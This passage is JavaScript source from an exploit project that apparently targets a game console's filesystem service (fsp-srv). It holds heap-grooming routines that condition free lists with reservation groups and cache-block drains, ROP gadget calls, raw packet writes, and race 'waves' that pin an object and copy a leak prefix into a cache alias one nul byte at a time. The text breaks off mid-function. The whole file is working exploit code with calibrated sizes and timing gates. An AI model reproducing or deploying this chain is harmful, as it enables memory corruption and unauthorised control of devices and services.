import coreRuntime, {waitMs} from "../runtime.mjs";
import {log, verboseLog, isVerboseLogging} from "../logger.mjs";
import {formatOpenFootprint, formatStepState, formatWarmupLine, formatWaveOutcome, formatWavePhaseLine, formatWaveStateLine, heapCounterAt} from "../log-format.mjs";
import {isPathSafeHeader, stepCount} from "../helpers/alias-header.mjs";
import {openReservationGroupCycle} from "../helpers/group-trace.mjs";
import {runArrayClassDrain} from "./drain.mjs";

const {
    GADGET_MEMSET,
    allocPage,
    call_rop,
    closeHandle,
    closeReservationGroup,
    executeWave,
    frameArgSlot,
    ipcStorageRead,
    openContentStorage,
    prepareReleaseRequest,
    readAllocationCounters,
    resetWaveState,
    roleSendCode,
    write32,
    write64,
    writeDirtyData
} = coreRuntime;

/**
 * Hold reservation groups across the pin and alias phases to condition the 0xD0 free list.
 *
 * @returns {Promise<object>} Open groups and their allocation-counter footprint, or a failure.
 */
export async function openPrePinConditioning({config, pktBuf, rootSession}) {
    if (config.PRE_PIN_GROUPS <= 0) {
        return {ok: true, skipped: true, groups: []};
    }

    const before = readAllocationCounters(rootSession, pktBuf);
    const groups = [];

    for (let groupIndex = 0; groupIndex < config.PRE_PIN_GROUPS; groupIndex++) {
        const group = openReservationGroupCycle({config, label: "pre-pin-" + groupIndex, pktBuf, rootSession});

        if (group?.ok !== true) {
            for (const openedGroup of groups) {
                closeReservationGroup(openedGroup, true, pktBuf);
            }

            return {ok: false, error: group?.error || "pre-pin reservation group failed"};
        }

        groups.push(group);
    }

    const after = readAllocationCounters(rootSession, pktBuf);
    await log("PRE-PIN: " + groups.length + " groups held" + formatOpenFootprint(before, after));

    return {ok: true, skipped: false, groups, before, after};
}

/**
 * Read cache blocks through the storage handle the run already holds until the pool is small
 * enough that the alias readback lands on `target`.
 *
 * The handle pays its fixed first-read cost during setup, so each distinct block read here
 * costs exactly one block and no heap object is created. Blocks stay held while the handle
 * is open, and closing it returns every one of them.
 *
 * The dose is derived, not given: `freeBlocks - reserve - targetBlocks`. That keeps the
 * request inside the free pool by construction, so it can neither push the readback past the
 * target nor exhaust the pool, which would make the pool grow for good.
 *
 * @param {object} input Conditioning inputs.
 * @param {object} input.config Exploit configuration.
 * @param {bigint} input.pktBuf Scratch packet for the counter reads.
 * @param {bigint} input.readBuf Destination buffer for the block reads.
 * @param {number} input.rootSession Root fsp-srv session handle.
 * @param {number} input.storageHandle Held content storage handle to read through.
 * @param {number|null} input.target Wanted counter 3 at the readback, or null to do nothing.
 * @returns {object} Blocks read and the numbers behind the dose, or why none were.
 */
export function conditionCacheBeforePin({config, pktBuf, readBuf, rootSession, storageHandle, target}) {
    if (!Number.isInteger(target) || target < 0) {
        return {ok: true, applied: 0, skipped: "schedule"};
    }

    if (!storageHandle) {
        return {ok: true, applied: 0, skipped: "no-storage-handle"};
    }

    const before = readAllocationCounters(rootSession, pktBuf);

    if (before === null) {
        return {ok: true, applied: 0, skipped: "counters-unreadable"};
    }

    const blockBytes = config.CACHE_BLOCK_BYTES;
    const stateBefore = heapCounterAt(before, 3);
    const freeBlocks = stateBefore === null ? 0 : Math.floor(stateBefore / blockBytes);
    const reserve = config.CONDITION_PIPELINE_BLOCKS;
    const targetBlocks = Math.floor(target / blockBytes);
    const wanted = freeBlocks - reserve - targetBlocks - config.CONDITION_READ_OVERHEAD_BLOCKS;

    if (wanted <= 0) {
        return {ok: true, applied: 0, skipped: "already-at-target", freeBlocks, reserve, targetBlocks, stateBefore};
    }

    /*
     * One handle carries a bounded number of blocks. Reaching the target from a pool larger
     * than that needs a second handle, which this phase does not open, so the shortfall is
     * reported rather than forced: forcing it would grow the pool.
     */
    const cap = config.CONDITION_MAX_BLOCKS_PER_STORAGE;
    const planned = Math.min(wanted, cap);
    let applied = 0;

    for (let block = 0; block < planned; block++) {
        const read = ipcStorageRead(storageHandle, block * blockBytes, 16, readBuf);

        if (!read || read.error !== 0) {
            return {ok: true, applied, skipped: "read-error", stateBefore};
        }

        applied++;
    }

    const after = readAllocationCounters(rootSession, pktBuf);

    return {ok: true, applied, planned, wanted, capped: wanted > cap, freeBlocks, reserve, targetBlocks,
        stateBefore, stateAfter: after === null ? null : heapCounterAt(after, 3)};
}

// ----- Candidate storage and cache alias (S13 and S14) -----

/**
 * S13: open the candidate storage and read the control bytes it has to match.
 * Nothing has been copied yet, so a failure here leaves no cache entry for
 * cleanup to retire. This runs after pin qualification and before the copy waves.
 */
export async function prepareCandidateStorage({
    config,
    helpers,
    candidateReady,
    pktBuf,
    rootSession,
    storageHandle,
    handleResources,
    onDrainSummary,
    workerStateSafe
}) {
    let candidateHandle = 0;
    let primeHex = "";
    let failureReason = null;
    let controlHex = "";
    let aliasControlHex = "";
    let allocationCost = null;
    let openCounters = null;
    let drain = null;
    let readbackBaselines = null;
    let baselinesCounters = null;

    if (candidateReady && workerStateSafe) {
        // Baseline read: one full cache block from offset 0 on the original storage.
        const controlBuf = allocPage(config.CONTROL_SIZE + 0x2000);
        call_rop(GADGET_MEMSET, controlBuf, 0xA5n, BigInt(config.CONTROL_SIZE));
        const controlRead = ipcStorageRead(storageHandle, 0, config.CONTROL_SIZE, controlBuf);

        if (controlRead.error === 0) {
            controlHex = helpers.readHexBytes(controlBuf, 16);
        }

        // Compare the alias target with the baseline on the original storage.
        const aliasBuf = allocPage(0x1000);
        call_rop(GADGET_MEMSET, aliasBuf, 0xA5n, 16n);
        const aliasRead = ipcStorageRead(storageHandle, config.ALIAS_OFFSET, 16, aliasBuf);

        if (aliasRead.error === 0) {
            aliasControlHex = helpers.readHexBytes(aliasBuf, 16);
        }

        const offsetsDistinct = controlHex && aliasControlHex && controlHex !== aliasControlHex;

        if (!offsetsDistinct) {
            if (!controlHex || !aliasControlHex) {
                failureReason = "baseline-control-read-failed";
            } else {
                failureReason = "baseline-offsets-not-distinct";
            }

            candidateReady = false;
        }
    }

    const drainEnabled = config.DRAIN_MODE === "strict" || config.DRAIN_MODE === "best-effort" ||
        config.DRAIN_MODE === "transient" || config.DRAIN_MODE === "held";

    if (candidateReady && workerStateSafe && drainEnabled) {
        drain = await runArrayClassDrain({config, drainStorages: handleResources.drainStorages,
            onSummary: onDrainSummary, pktBuf, rootSession});

        if (!drain.ok && config.DRAIN_MODE === "strict") {
            failureReason = "drain-" + drain.verdict;
            candidateReady = false;
        }
    }

    /*
     * In-wave mode opens the candidate but reads nothing: the read role creates the array
     * inside the first copy wave, at the heap state that wave builds, instead of at the
     * inter-wave state every calibrated distance was measured against.
     */
    const deferredPrimeRead = config.CANDIDATE_READ_IN_WAVE === true;

    if (candidateReady && workerStateSafe) {
        const countersBefore = readAllocationCounters(rootSession, pktBuf);
        let beforeHeap = null;

        if (countersBefore) {
            beforeHeap = countersBefore[5];
        }

        candidateHandle = openContentStorage(rootSession);

        if (!candidateHandle) {
            failureReason = "candidate-storage-open-failed";
        } else {
            if (!deferredPrimeRead) {
                const primeBuf = allocPage(0x1000);
                call_rop(GADGET_MEMSET, primeBuf, 0xA5n, 16n);
                const primeRead = ipcStorageRead(candidateHandle, 0, 16, primeBuf);

                if (primeRead.error === 0) {
                    primeHex = helpers.readHexBytes(primeBuf, 16);
                }

                const primeMatchesControl = primeHex && primeHex === controlHex;

                if (!primeHex) {
                    failureReason = "candidate-prime-read-failed";
                } else if (!primeMatchesControl) {
                    failureReason = "candidate-prime-mismatch";
                }
            }

            const countersAfter = readAllocationCounters(rootSession, pktBuf);
            let afterHeap = null;

            if (countersAfter) {
                afterHeap = countersAfter[5];
            }

            if (beforeHeap !== null && afterHeap !== null) {
                allocationCost = beforeHeap - afterHeap;
            }

            if (countersBefore || countersAfter) {
                openCounters = {before: countersBefore, after: countersAfter};
            }
        }

        /*
         * Prime the readback slots after the allocation counters, so allocation cost
         * measures only the open and the prime. Slots 1 to 9 get a real block each; slot 0
         * keeps the offset-0 block the alias turns into the prime. The nine block fills are
         * the largest counter-3 consumer between the candidate open and the alias entry,
         * so a verbose run brackets them with their own counters and logs them as an open.
         */
        if (candidateHandle && !failureReason && !deferredPrimeRead) {
            const traceBaselines = isVerboseLogging();
            const baselinesBefore = traceBaselines ? readAllocationCounters(rootSession, pktBuf) : null;

            readbackBaselines = helpers.captureReadbackBaselines(candidateHandle,
                                                                 config, aliasControlHex);

            const baselinesAfter = traceBaselines ? readAllocationCounters(rootSession, pktBuf) : null;

            if (baselinesBefore || baselinesAfter) {
                baselinesCounters = {before: baselinesBefore, after: baselinesAfter};
            }
        }
    }

    if (!workerStateSafe) {
        failureReason = "worker-state-unsafe";
    } else if (!failureReason && !candidateReady) {
        failureReason = "candidate-not-ready";
    } else if (!failureReason && !candidateHandle) {
        failureReason = "candidate-storage-open-failed";
    } else if (!failureReason && !primeHex && !deferredPrimeRead) {
        failureReason = "candidate-prime-read-failed";
    }

    if (config.DRAIN_MODE === "transient" && handleResources.drainStorages.length > 0) {
        let releasedStorages = 0;

        while (handleResources.drainStorages.length > 0) {
            closeHandle(handleResources.drainStorages.pop());
            releasedStorages++;
        }

        // This precedes core.js's candidate OPEN lines; heap state after release is the intended observation.
        await log("DRAIN: released " + releasedStorages + " storages before the copy waves.");
    }

    return {ok: true, candidateReady, candidateHandle, primeHex,
        candidateReadPending: deferredPrimeRead, controlHex,
        aliasControlHex, readbackBaselines, baselinesCounters, allocationCost, openCounters, drain, failureReason};
}

/**
 * Allocate the buffers the direct path needs and initialize its pin state.
 */
export function prepareDirectAliasState(config) {
    const dirtyWriteBuf = allocPage(config.DIRTY_FILE_SIZE + 0x2000);
    call_rop(GADGET_MEMSET, dirtyWriteBuf, 0x66n, BigInt(config.DIRTY_FILE_SIZE));
    const dirtyWritePkt = allocPage(0x2000);

    return {
        dirtyWriteBuf,
        dirtyWritePkt,
        pinHandle: 0,
        pinFirstWaveQualified: false,
        wavesJoined: 0,
        wavesStarted: 0,
        workerStateSafe: true
    };
}

/**
 * Create and qualify the pin before the candidate storage exists. The candidate's
 * cache entry is allocated afterward, and every copy wave reuses this handle with
 * `cmd 1009`.
 *
 * A pin wave is also a wave: the dirty write, reservation release and path copy
 * churn the allocator. The warm-up schedule adds measured allocator churn before the
 * candidate opens; retain it as a tunable because the limited A/B runs do not establish
 * a minimum count that preserves alias success.
 *
 * Returns the waves it spent and whether the pin qualified; the caller decides what
 * an unqualified pin means for the rest of the attempt.
 */
export async function installDirectPin({
    config,
    helpers,
    copy,
    dirtyWriteBuf,
    dirtyWritePkt,
    warmupWaves = 0,
    shouldStop = null,
    onPinHandle = null
}) {
    const {
        REQ,
        analysis,
        dirtyFilePath,
        fragmentBufs,
        gates,
        markerOffset,
        pinPkt,
        pktBuf,
        rawScheduling,
        rootSession,
        savedHandle,
        sendIndices,
        triggerBuf,
        triggerHandle,
        waveData,
        waveExtra,
        workerResources
    } = copy;

    let pinHandle = 0;
    let pinFirstWaveQualified = false;
    let wavesJoined = 0;
    let wavesStarted = 0;
    let workerStateSafe = true;
    let pinWaves = 0;
    let warmupSpent = 0;
    let failureReason = null;
    let diagnostics = null;
    let stateAfter = null;
    let groupTraceLogged = false;
    let warmupStart = null;
    let warmupEnd = null;
    let previousPinStateKey = "";
    let frozenPinWaves = 0;

    /*
     * A sequential open allocates the same 6960-byte object without entering a wave, so
     * the pin needs no race and no qualification gates. The counters around it still
     * report the cost, which is the signal that a different build needs a different
     * PINNING_ALLOCATION_BYTES.
     */
    if (config.DIRECT_PIN_IN_WAVE === false) {
        /*
         * The pin wave releases its 59-object group just before W9 opens the pin. Arm 2
         * replays that order without the wave: open the group, release it, then open the
         * pin. The group's 3 pages are back in the buddy before the candidate, which is the
         * class-13 actor that can place the candidate's 3-page slab.
         */
        if (config.DIRECT_PIN_GROUP_RELEASE === true) {
            const group = openReservationGroupCycle({
                config,
                label: "pin-group-sequential",
                pktBuf,
                rootSession
            });

            if (group?.ok !== true) {
                return {ok: false, pinHandle: 0, pinFirstWaveQualified: false,
                    wavesJoined: 0, wavesStarted: 0, workerStateSafe: true,
                    pinWaves: 0, warmupWaves: 0, waves: 0, diagnostics: null,
                    stateAfter: null, failureReason: "pin-group-open-failed"};
            }

            closeReservationGroup(group, true, pktBuf);
            await verboseLog("PIN GROUP: released 59 reservations before the pin open.");
        }

        const beforePin = readAllocationCounters(rootSession, pktBuf);

        pinHandle = openContentStorage(rootSession);

        if (onPinHandle) {
            onPinHandle(pinHandle || 0);
        }

        if (!pinHandle) {
            return {ok: false, pinHandle: 0, pinFirstWaveQualified: false,
                wavesJoined: 0, wavesStarted: 0, workerStateSafe: true,
                pinWaves: 0, warmupWaves: 0, waves: 0, diagnostics: null,
                stateAfter: null, failureReason: "pin-open-failed"};
        }

        const afterPin = readAllocationCounters(rootSession, pktBuf);

        pinFirstWaveQualified = true;

        if (beforePin && afterPin) {
            /* Same convention as the wave: free space consumed, so a pin reads positive. */
            diagnostics = {persistentBytes: Number(beforePin[5]) - Number(afterPin[5])};
        }
    }

    /*
     * One body, two phases: create the pin until it qualifies, then spend the warm-up
     * waves reusing it. A warm-up wave passes `createPinThisWave = false`, so its own
     * pin checks are trivially satisfied and it only churns the heap.
     */
    while (!shouldStop?.() &&
        (pinFirstWaveQualified
            ? warmupSpent < warmupWaves
            : pinWaves < config.MAX_PIN_WAVES)) {
        const createPinThisWave = !pinFirstWaveQualified;

        if (createPinThisWave) {
            pinWaves++;
        } else {
            warmupSpent++;
        }

        const pinLabel = createPinThisWave ? "pin" : "warmup";
        const pinIndex = createPinThisWave ? pinWaves : warmupSpent;

        if (config.WAVE_PHASE_MARKERS) {
            await verboseLog(formatWavePhaseLine(pinLabel, pinIndex, "start"));
        }

        if (config.PIN_SKIP_DIRTY_WRITE === true) {
            if (config.WAVE_PHASE_MARKERS) {
                await verboseLog(formatWavePhaseLine(pinLabel, pinIndex, "dirty-skipped"));
            }
        } else if (!writeDirtyData(savedHandle, dirtyFilePath, config.DIRTY_FILE_SIZE,
                                   dirtyWriteBuf, dirtyWritePkt)) {
            failureReason = "dirty-write-failed";
            break;
        } else if (config.WAVE_PHASE_MARKERS) {
            await verboseLog(formatWavePhaseLine(pinLabel, pinIndex, "dirty-written"));
        }

        resetWaveState(waveData.frames, waveData.backups, REQ,
                       waveData.pktBackups, gates, waveExtra);

        const payloadSetup = helpers.configurePayload([], {config, markerOffset,
            REQ, fragmentBufs, triggerBuf});

        if (!payloadSetup.configured) {
            failureReason = "payload-setup-failed";
            break;
        }

        const group = openReservationGroupCycle({config, label: "pin-group-cycle", pktBuf, rootSession});

        if (!group.ok) {
            failureReason = "reservation-failed";
            break;
        }

        /*
         * Once per attempt: the group is one 59-object carve, so a fresh slab here is the
         * first page-sized step of the copy phase and the number the drain analysis needs.
         */
        if (!groupTraceLogged) {
            groupTraceLogged = true;

            if (isVerboseLogging()) {
                await verboseLog("OPEN: label=pin-group" + formatOpenFootprint(group.before, group.held));
            }
        }

        prepareReleaseRequest(REQ[9], waveData.frames, sendIndices, group);
        write64(frameArgSlot(waveData.frames[12].frame,
                             waveData.frames[12].count, sendIndices[12], 0),
                BigInt(triggerHandle));
        write32(pinPkt + 0x18n, BigInt(createPinThisWave ? 200 : 1009));

        if (config.WAVE_PHASE_MARKERS) {
            await verboseLog(formatWavePhaseLine(pinLabel, pinIndex, "group-held"));
        }

        /*
         * The bottleneck ablation changes only the pin wave's read size, not the packet
         * shape: REQ[1] carries the size in its B descriptor and in the SFCI. The copy waves
         * run after this call, so the full size is restored before they see the packet.
         */
        const pinBottleneckSkipped = config.PIN_SKIP_BOTTLENECK === true;

        if (pinBottleneckSkipped) {
            write32(REQ[1] + 8n, 0x100n);
            write32(REQ[1] + 0x38n, 0x100n);
        }

        const pinRoles = Array.isArray(config.PIN_WORKER_ROLES) && config.PIN_WORKER_ROLES.length
            ? config.PIN_WORKER_ROLES : config.workerRoles;
        const wave = executeWave(waveData.frames, rawScheduling,
                                 workerResources, gates, sendIndices,
                                 pinRoles);

        if (pinBottleneckSkipped) {
            write32(REQ[1] + 8n, BigInt(config.WAVE_READ_SIZE));
            write32(REQ[1] + 0x38n, BigInt(config.WAVE_READ_SIZE));
        }

        if (wave.started === pinRoles.length) {
            wavesStarted++;
        }

        if (wave.created < pinRoles.length ||
            wave.pinned < pinRoles.length ||
            wave.started < pinRoles.length) {

            const relCode = roleSendCode(waveData.frames, 9, sendIndices[9]);
            closeReservationGroup(group,
                                  wave.created < pinRoles.length ||
                relCode !== 0, pktBuf);
            workerStateSafe = wave.workerStateSafe === true;
            failureReason = "worker-start-failed";
            break;
        }

        if (wave.joined < pinRoles.length) {
            workerStateSafe = false;
            failureReason = "worker-join-failed";
            break;
        }

        wavesJoined++;

        const result = helpers.analyzeWave(createPinThisWave ? "direct-pin" : "direct-warmup",
                                           wave, waveData, group, createPinThisWave,
                                           {...analysis, pinHandle, pinFirstWaveQualified});
        const previousPinHandle = pinHandle;
        pinHandle = result.pinHandle;

        if (onPinHandle && pinHandle !== previousPinHandle) {
            onPinHandle(pinHandle || 0);
        }

        pinFirstWaveQualified = result.pinFirstWaveQualified;

        /*
         * Only the wave that creates the pin measures its cost. A warm-up wave reports
         * `persistentBytes: null`, so taking its diagnostics overwrote the measurement and
         * every run with warm-up waves logged `Pin:` without `cost=`.
         */
        if (result.pinDiagnostics?.created) {
            diagnostics = result.pinDiagnostics;
        }

        stateAfter = result.counterVector?.after || stateAfter;

        /*
         * The warm-up span, taken from the vectors the wave analysis already read: the first
         * warm-up wave's `before` and the last one's `after`. No extra IPC, and it answers the
         * one question the offset calibration depends on: does the warm-up itself carve a slab.
         */
        if (!createPinThisWave) {
            warmupStart = warmupStart || result.counterVector?.before || null;
            warmupEnd = result.counterVector?.after || warmupEnd;
        }

        const releaseWasSent = roleSendCode(waveData.frames, 9, sendIndices[9]) === 0;
        closeReservationGroup(group, !releaseWasSent, pktBuf);

        /*
         * A pin wave always fails `pre-release`: the pin itself consumes 6960 of the 12272
         * bytes the group released, which is below the 9728 minimum by construction. Its
         * verdict is `pinFirstWaveQualified`, not the window.
         */
        const pinWaveAccepted = createPinThisWave
            ? result.pinFirstWaveQualified === true
            : result.window === true;

        await verboseLog(formatWaveStateLine(createPinThisWave ? "pin" : "warmup",
                                             createPinThisWave ? pinWaves : warmupSpent,
                                             pinWaveAccepted, result.rejections,
                                             result.counterVector, formatWaveOutcome(result)));

        /* A pin that answered but missed its window cannot anchor the later copies. */
        if (!pinFirstWaveQualified && pinHandle) {
            closeHandle(pinHandle);
            pinHandle = 0;

            if (onPinHandle) {
                onPinHandle(0);
            }
        }

        if (result.commitResult !== 0) {
            failureReason = "commit-not-confirmed";
            break;
        }

        /*
         * A pin wave that leaves every counter exactly where the previous one found it will
         * repeat itself: same reservations, same pin open, same release. The retry is not free
         * (a 7 MiB dirty write and a full wave of exposure each time), and the user logs show a
         * console where all five waves produced byte-identical vectors and the same rejection.
         * One repeat is allowed, because a frozen vector does not prove the timing is frozen and
         * the window is a timing measurement the counters cannot see.
         */
        const pinState = pinStateKey(result.counterVector);

        if (pinFirstWaveQualified) {
            frozenPinWaves = 0;
        } else if (pinState === previousPinStateKey) {
            frozenPinWaves++;
        } else {
            frozenPinWaves = 0;
        }

        previousPinStateKey = pinState;

        if (frozenPinWaves >= config.PIN_FROZEN_WAVE_REPEATS) {
            failureReason = "pin-state-frozen";
            await verboseLog("PIN: this wave left the heap counters of the previous one unchanged, " +
                "so the next wave would repeat the same state; stopping the pin phase here.");
            break;
        }

        await waitMs(0);
    }

    const pinReady = pinFirstWaveQualified && !failureReason;

    if (warmupSpent > 0 && warmupStart && warmupEnd) {
        await verboseLog(formatWarmupLine(warmupSpent, warmupStart, warmupEnd));
    }

    return {ok: pinReady, pinHandle, pinFirstWaveQualified,
        wavesJoined, wavesStarted, workerStateSafe, pinWaves, warmupWaves: warmupSpent,
        waves: pinWaves + warmupSpent, diagnostics, stateAfter,
        failureReason: failureReason || (pinFirstWaveQualified ? null : "pin-not-qualified")};
}

/**
 * Identity of the heap state a wave saw, for the frozen-state check in `installDirectPin`: the
 * four snapshots the wave already reads, so the check costs no IPC. A warm-up wave reports no
 * vector, which is why the caller only compares the waves that create the pin.
 *
 * Exported so the rule can be tested without a console, the way `learnPinCost` is.
 */
export function pinStateKey(counterVector) {
    if (!counterVector) {
        return "";
    }

    const snapshots = [counterVector.before, counterVector.held, counterVector.pre, counterVector.after];
    const parts = snapshots.map(snapshot => {
        if (!Array.isArray(snapshot)) {
            return "-";
        }

        return snapshot.join(",");
    });

    return parts.join("|");
}

/**
 * S14: copy the candidate into the cache alias, one nul-write step at a time. A
 * step is accepted when a single wave stays inside its window, holds enough of
 * the field in cache, and changes no path it should not.
 *
 * `copy` is the address bag the caller already built. It carries the packets,
 * the wave layout and the analysis subset, so this step never needs a second bag.
 * `waveState` carries the counters and worker verdict from the pin and warm-up
 * waves. The candidate already exists, and the copy waves reuse the qualified pin.
 */
export async function installCacheAlias({
    config,
    helpers,
    copy,
    waveState,
    candidateHandle,
    primeHex,
    controlHex = "",
    candidateReadPending = false,
    candidateReadBuf = 0,
    renamePathBuffers = null,
    reportProgress = null,
    shouldStop = null
}) {
    const {
        REQ,
        analysis,
        dirtyFilePath,
        dirtyWriteBuf,
        dirtyWritePkt,
        fragmentBufs,
        gates,
        markerOffset,
        pinPkt,
        pktBuf,
        rawScheduling,
        rootSession,
        savedHandle,
        sendIndices,
        triggerBuf,
        triggerHandle,
        waveData,
        waveExtra,
        workerResources
    } = copy;

    let workerStateSafe = waveState.workerStateSafe;
    let wavesJoined = waveState.wavesJoined;
    let wavesStarted = waveState.wavesStarted;
    let groupTraceLogged = false;
    let copyGroupDelta = null;
    let pinHandle = analysis.pinHandle || 0;
    let pinFirstWaveQualified = analysis.pinFirstWaveQualified === true;
    let candidateCacheNeedsRetirement = false;
    let stoppedByUser = Boolean(shouldStop?.());

    /*
     * The in-wave read fires on the first copy wave only: the array it creates lives as long
     * as the candidate storage is open, so re-sending it would add cache traffic without
     * moving the allocation. `candidatePrimeHex` stays empty until that wave reports back.
     */
    let candidateReadPendingState = candidateReadPending === true &&
        candidateReadBuf !== 0 && candidateHandle > 0;
    let candidatePrimeHex = primeHex;

    let aliasInstalled = false;
    let copyWavesTotal = 0;
    let canaryFlipWaves = 0;
    let canaryTypeFlipWaves = 0;
    let canaryReadFailWaves = 0;
    let copyStepsCompleted = 0;
    let copyStepsExpected = 0;
    let copyEndState = null;
    let copyFailureReason = null;
    const copyStepFailures = [];
    const copyFailureCounts = Object.create(null);

    const noteCopyFailure = reason => {
        copyFailureCounts[reason] = (copyFailureCounts[reason] || 0) + 1;
    };

    if (stoppedByUser) {
        copyFailureReason = "stopped-by-user";
    } else if (!workerStateSafe) {
        copyFailureReason = "worker-state-unsafe";
    } else if (!candidateHandle) {
        copyFailureReason = "candidate-storage-unavailable";
    } else if (!primeHex && !candidateReadPendingState) {
        copyFailureReason = "candidate-prime-read-unavailable";
    }

    /*
     * A pending in-wave read stands in for the prime bytes: the entry exists as soon as the
     * candidate storage is open, and the read that proves it runs inside the first wave.
     */
    if (hasCacheAliasPrerequisites(workerStateSafe, candidateHandle,
                                   primeHex || candidateReadPendingState, stoppedByUser)) {

        /*
         * The 18-byte leak prefix is the alias offset as 8 bytes little-endian, the
         * eight-byte range, the data flag, and the NUL that leaves the entry clean. A
         * step writes up to one zero byte, so the plan length is the header's zero
         * count, not a fixed seven.
         */
        const leakPrefix = config.CACHE_ALIAS_PREFIX.slice();
        const steps = helpers.nulWrites(leakPrefix);
        copyStepsExpected = steps.length;

        /*
         * The header travels as a path, so a byte the normalizer cannot read makes every
         * step copy nothing while the wave gates still pass. Reject the plan here, before
         * the copy spends a wave, and name the reason.
         */
        if (!isPathSafeHeader(leakPrefix)) {
            copyFailureReason = "header-not-path-safe";
            noteCopyFailure(copyFailureReason);
        } else if (steps.length !== stepCount(leakPrefix)) {
            copyFailureReason = "invalid-copy-plan";
            noteCopyFailure("invalid-copy-plan");
        } else {
            let allStepsOk = true;

            /*
             * The first field copy can dirty the cache entry even when a later
             * timing gate rejects that wave, so cleanup has to retire it.
             */
            candidateCacheNeedsRetirement = true;

            for (let stepIdx = 0; stepIdx < steps.length &&
                !stoppedByUser && !shouldStop?.(); stepIdx++) {
                const step = steps[stepIdx];
                let stepConfirmed = false;
                let stepAttempts = 0;
                let stepWindowFail = 0;
                let stepPreLow = 0;
                let stepPathMiss = 0;
                const stepGateFailures = Object.create(null);
                const stepShapeMissing = Object.create(null);
                const stepPathReplyFailures = Object.create(null);
                const stepSendFailures = Object.create(null);
                const stepMarginRange = {min: null, max: null};
                const stepCacheRange = {min: null, max: null};
                let stepHardFailure = null;
                let stepLastState = null;
                let acceptedResult = null;
                let stepProgressReported = false;
                const stepProgressThreshold = Math.ceil(config.MAX_COPY_WAVES_PER_STEP / 2);

                for (let waveAttempt = 0;
                    waveAttempt < config.MAX_COPY_WAVES_PER_STEP &&
                    !stoppedByUser && !shouldStop?.(); waveAttempt++) {
                    stepAttempts++;

                    const copyLabel = (stepIdx + 1) + "/" + steps.length;

                    if (config.WAVE_PHASE_MARKERS) {
                        await verboseLog(formatWavePhaseLine(copyLabel, stepAttempts, "start"));
                    }

                    if (!writeDirtyData(savedHandle, dirtyFilePath, config.DIRTY_FILE_SIZE,
                                        dirtyWriteBuf, dirtyWritePkt)) {
                        stepHardFailure = "dirty-write-failed";
                        noteCopyFailure(stepHardFailure);
                        allStepsOk = false; break;
                    }

                    if (config.WAVE_PHASE_MARKERS) {
                        await verboseLog(formatWavePhaseLine(copyLabel, stepAttempts, "dirty-written"));
                    }

                    resetWaveState(waveData.frames, waveData.backups, REQ,
                                   waveData.pktBackups, gates, waveExtra);
                    const payloadSetup = helpers.configurePayload(step.bytes, {config,
                        markerOffset, REQ, fragmentBufs, triggerBuf});

                    if (!payloadSetup.configured) {
                        stepHardFailure = "payload-setup-failed";
                        noteCopyFailure(stepHardFailure);
                        allStepsOk = false; break;
                    }

                    let renameInputBefore = null;

                    if (renamePathBuffers && isVerboseLogging()) {
                        renameInputBefore = helpers.captureRenameInputState(REQ, renamePathBuffers, config.workerRoles);
                    }

                    const group = openReservationGroupCycle({config, label: "copy-group-cycle", pktBuf, rootSession});

                    if (!group.ok) {
                        stepHardFailure = "reservation-failed";
                        noteCopyFailure(stepHardFailure);
                        allStepsOk = false; break;
                    }

                    /* One line per attempt: whether the group carved a fresh slab here too. */
                    if (!groupTraceLogged) {
                        groupTraceLogged = true;
                        copyGroupDelta = group.before && group.held
                            ? Number(group.before[5]) - Number(group.held[5]) : null;

                        if (isVerboseLogging()) {
                            await verboseLog("OPEN: label=copy-group" + formatOpenFootprint(group.before, group.held));
                        }
                    }

                    if (config.WAVE_PHASE_MARKERS) {
                        await verboseLog(formatWavePhaseLine(copyLabel, stepAttempts, "group-held"));
                    }

                    prepareReleaseRequest(REQ[9], waveData.frames,
                                          sendIndices, group);
                    write64(frameArgSlot(waveData.frames[12].frame,
                                         waveData.frames[12].count, sendIndices[12], 0),
                            BigInt(triggerHandle));
                    const createPinThisWave = pinHandle === 0;
                    write32(pinPkt + 0x18n, BigInt(createPinThisWave ? 200 : 1009));

                    /*
                     * The candidate-read slot is added to this wave only, and its handle is
                     * patched into the frame here: the candidate is opened after the plans are
                     * built, so the handle cannot be baked in at setup. The trigger uses the
                     * same late-patch mechanism.
                     */
                    const launchCandidateRead = candidateReadPendingState;
                    const waveRoles = helpers.rolesForWave(config, launchCandidateRead);
                    const expectedWorkers = waveRoles.length;

                    if (launchCandidateRead) {
                        const readIdx = config.CANDIDATE_READ_ROLE;
                        write64(frameArgSlot(waveData.frames[readIdx].frame,
                                             waveData.frames[readIdx].count,
                                             sendIndices[readIdx], 0),
                                BigInt(candidateHandle));
                    }

                    const wave = executeWave(waveData.frames, rawScheduling,
                                             workerResources, gates, sendIndices,
                                             waveRoles);

                    if (wave.started === expectedWorkers) {
                        wavesStarted++;
                    }

                    if (wave.created < expectedWorkers ||
                        wave.pinned < expectedWorkers ||
                        wave.started < expectedWorkers) {

                        const relCode = roleSendCode(waveData.frames, 9, sendIndices[9]);
                        closeReservationGroup(group,
                                              wave.created < expectedWorkers ||
                                relCode !== 0, pktBuf);

                        if (wave.created === expectedWorkers &&
                            wave.pinned < expectedWorkers) {
                            stepHardFailure = "worker-pinning-failed";
                        } else {
                            stepHardFailure = "worker-start-failed";
                        }

                        noteCopyFailure(stepHardFailure);
                        workerStateSafe = wave.workerStateSafe === true;
                        allStepsOk = false; break;
                    }

                    if (wave.joined < expectedWorkers) {
                        workerStateSafe = false;
                        stepHardFailure = "worker-join-failed";
                        noteCopyFailure(stepHardFailure);
                        allStepsOk = false; break;
                    }

                    wavesJoined++;

                    /*
                     * The read is observed after the wave, never before it: the copy step has
                     * already been sent, so a failure here ends the step and lets cleanup retire
                     * the entry instead of pretending the write did not happen.
                     */
                    if (launchCandidateRead) {
                        candidateReadPendingState = false;
                        candidatePrimeHex = helpers.readHexBytes(candidateReadBuf,
                                                                 config.CANDIDATE_READ_BYTES);

                        /*
                         * Offset 0 on the candidate has to return what offset 0 returns on the
                         * original storage. Comparing it to the alias offset instead would always
                         * fail, because S13 refuses a candidate whose two control reads match.
                         */
                        if (!candidatePrimeHex) {
                            stepHardFailure = "candidate-read-failed";
                        } else if (candidatePrimeHex !== controlHex) {
                            stepHardFailure = "candidate-read-mismatch";
                        }

                        if (stepHardFailure) {
                            noteCopyFailure(stepHardFailure);
                            closeReservationGroup(group,
                                                  roleSendCode(waveData.frames, 9,
                                                               sendIndices[9]) !== 0, pktBuf);
                            allStepsOk = false;
                            break;
                        }
                    }

                    const wResult = helpers.analyzeWave("cache-" + stepIdx,
                                                        wave, waveData, group, createPinThisWave,
                                                        {...analysis, pinHandle, pinFirstWaveQualified,
